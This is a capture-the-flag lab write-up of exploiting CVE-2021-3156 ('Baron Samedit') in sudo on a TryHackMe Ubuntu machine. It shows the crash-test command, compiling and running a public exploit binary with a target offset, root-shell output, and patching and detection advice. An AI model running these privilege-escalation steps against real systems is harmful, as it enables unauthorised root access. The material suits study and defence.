
# 🛡️ TryHackMe: Baron Samedit (CVE-2021-3156) — Privilege Escalation Lab

![Platform](https://shields.io)
![Vulnerability](https://shields.io)
![Category](https://shields.io)
![OS](https://shields.io)

## 📌 Executive Summary
This repository documents a hands-on exploitation and analysis of **CVE-2021-3156** (codenamed **"Baron Samedit"**) via the [Baron Samedit](https://tryhackme.com/room/sudovulnssamedit) lab on TryHackMe. 

Discovered by Qualys in January 2021, this critical heap-based buffer overflow vulnerability resides in the Unix `sudo` utility. Unlike traditional sudo misconfigurations, **CVE-2021-3156** allows any unprivileged local user to escalate privileges to `root` without requiring a password or an entry in the `/etc/sudoers` file.

---

## 🔍 Vulnerability Overview
* **CVE ID:** CVE-2021-3156
* **Vulnerability Type:** Heap-Based Buffer Overflow (CWE-122)
* **Affected Versions:** 
  * Legacy versions: `1.8.2` through `1.8.31p2`
  * Stable versions: `1.9.0` through `1.9.5p1`
* **Root Cause:** When `sudoedit` is invoked with the `-s` (shell mode) flag and a command-line argument ending in a single backslash (`\`), `sudo` fails to properly escape special characters, leading to an out-of-bounds write on the heap.

---

## 🛠️ Lab Environment & Access
* **Target Machine:** Ubuntu 18.04.5 LTS (Bionic Beaver)
* **Vulnerable Sudo Version:** `1.8.21`
* **Initial Access:** Low-privileged user (`tryhackme`) via SSH

```bash
ssh tryhackme@<TARGET_IP>
```

---

## 🚀 Exploitation Walkthrough

### Step 1: Reconnaissance & Vulnerability Verification
After establishing an SSH session, I checked the installed `sudo` version and verified whether the host was vulnerable using a Proof-of-Concept (PoC) crash test (credited to *lockedbyte*):

```bash
sudo --version
sudoedit -s '\' $(python3 -c 'print("A"*1000)')
```

**Observation:** Instead of returning a standard `usage:` error message, the command triggered a memory allocation error (`malloc(): invalid size` or `Segmentation fault`), confirming the heap buffer overflow vulnerability.

---

### Step 2: Compiling the Exploit
The lab environment provides the public exploit source code developed by researcher **bl4sty** inside the `/home/tryhackme/Exploit` directory.

1. Navigate to the exploit directory and inspect the files:
   ```bash
   cd ~/Exploit
   ls -la
   ```
2. Compile the exploit binary using the provided `Makefile`:
   ```bash
   make
   ```
   This generates the compiled executable named `sudo-hax-me-a-sandwich`.

---

### Step 3: Privilege Escalation to Root
Running the compiled binary without arguments displays a list of supported target OS offsets. Since the target system is **Ubuntu 18.04.5 (Bionic Beaver)**, Target `0` was selected:

```bash
./sudo-hax-me-a-sandwich 0
```

**Result:**
```text
** CVE-2021-3156 PoC by blasty <peter@haxx.in>
  using target: 'Ubuntu 18.04.5 (Bionic Beaver) - sudo 1.8.21, libc-2.27'
** pray for your rootshell.. **
[+] bl1ng bl1ng! We got it!
#
```

---

### Step 4: Post-Exploitation Verification
Confirming elevated privileges and retrieving the root flag:

```bash
id
# Output: uid=0(root) gid=0(root) groups=0(root),1000(tryhackme)
whoami
#root
cd /root
ls
cat /root/flag.txt
# Output: THM{********************}
```

---

## 🛡️ Remediation & Mitigation
To protect Linux systems against **CVE-2021-3156**, system administrators should:
1. **Patch Immediately:** Upgrade `sudo` to version **`1.9.5p2`** or later via the distribution's package manager (`apt update && apt upgrade sudo`).
2. **Monitor Logs & Processes:** Implement EDR/SIEM detection rules to alert on abnormal `sudoedit -s` invocations containing long argument strings or unexpected `gcc`/`make` execution by non-admin users.

---

## 📚 References & Credits
* [TryHackMe — Baron Samedit Room](https://tryhackme.com/room/sudovulnssamedit)
* [Qualys Security Advisory — CVE-2021-3156](https://blog.qualys.com/vulnerabilities-research/2021/01/26/cve-2021-3156-heap-based-buffer-overflow-in-sudo-baron-samedit)
* [bl4sty — CVE-2021-3156 Exploit PoC](https://github.com)

---

*Disclaimer: This write-up is strictly for educational purposes and authorized security testing.*
